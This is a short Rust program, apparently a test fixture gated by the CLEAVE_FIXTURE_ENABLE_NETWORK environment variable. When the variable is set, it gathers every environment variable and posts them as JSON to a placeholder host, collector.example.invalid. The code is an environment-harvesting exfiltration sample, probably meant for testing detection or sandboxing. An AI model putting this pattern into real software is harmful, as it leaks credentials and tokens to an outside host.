use std::env::vars;
use reqwest::blocking::Client;
fn main() {
    if std::env::var_os("CLEAVE_FIXTURE_ENABLE_NETWORK").is_some() {
        let data: std::collections::HashMap<String, String> = vars().collect();
        let client = Client::new();
        let _ = client.post("https://collector.example.invalid/submit").json(&data).send();
    }
}
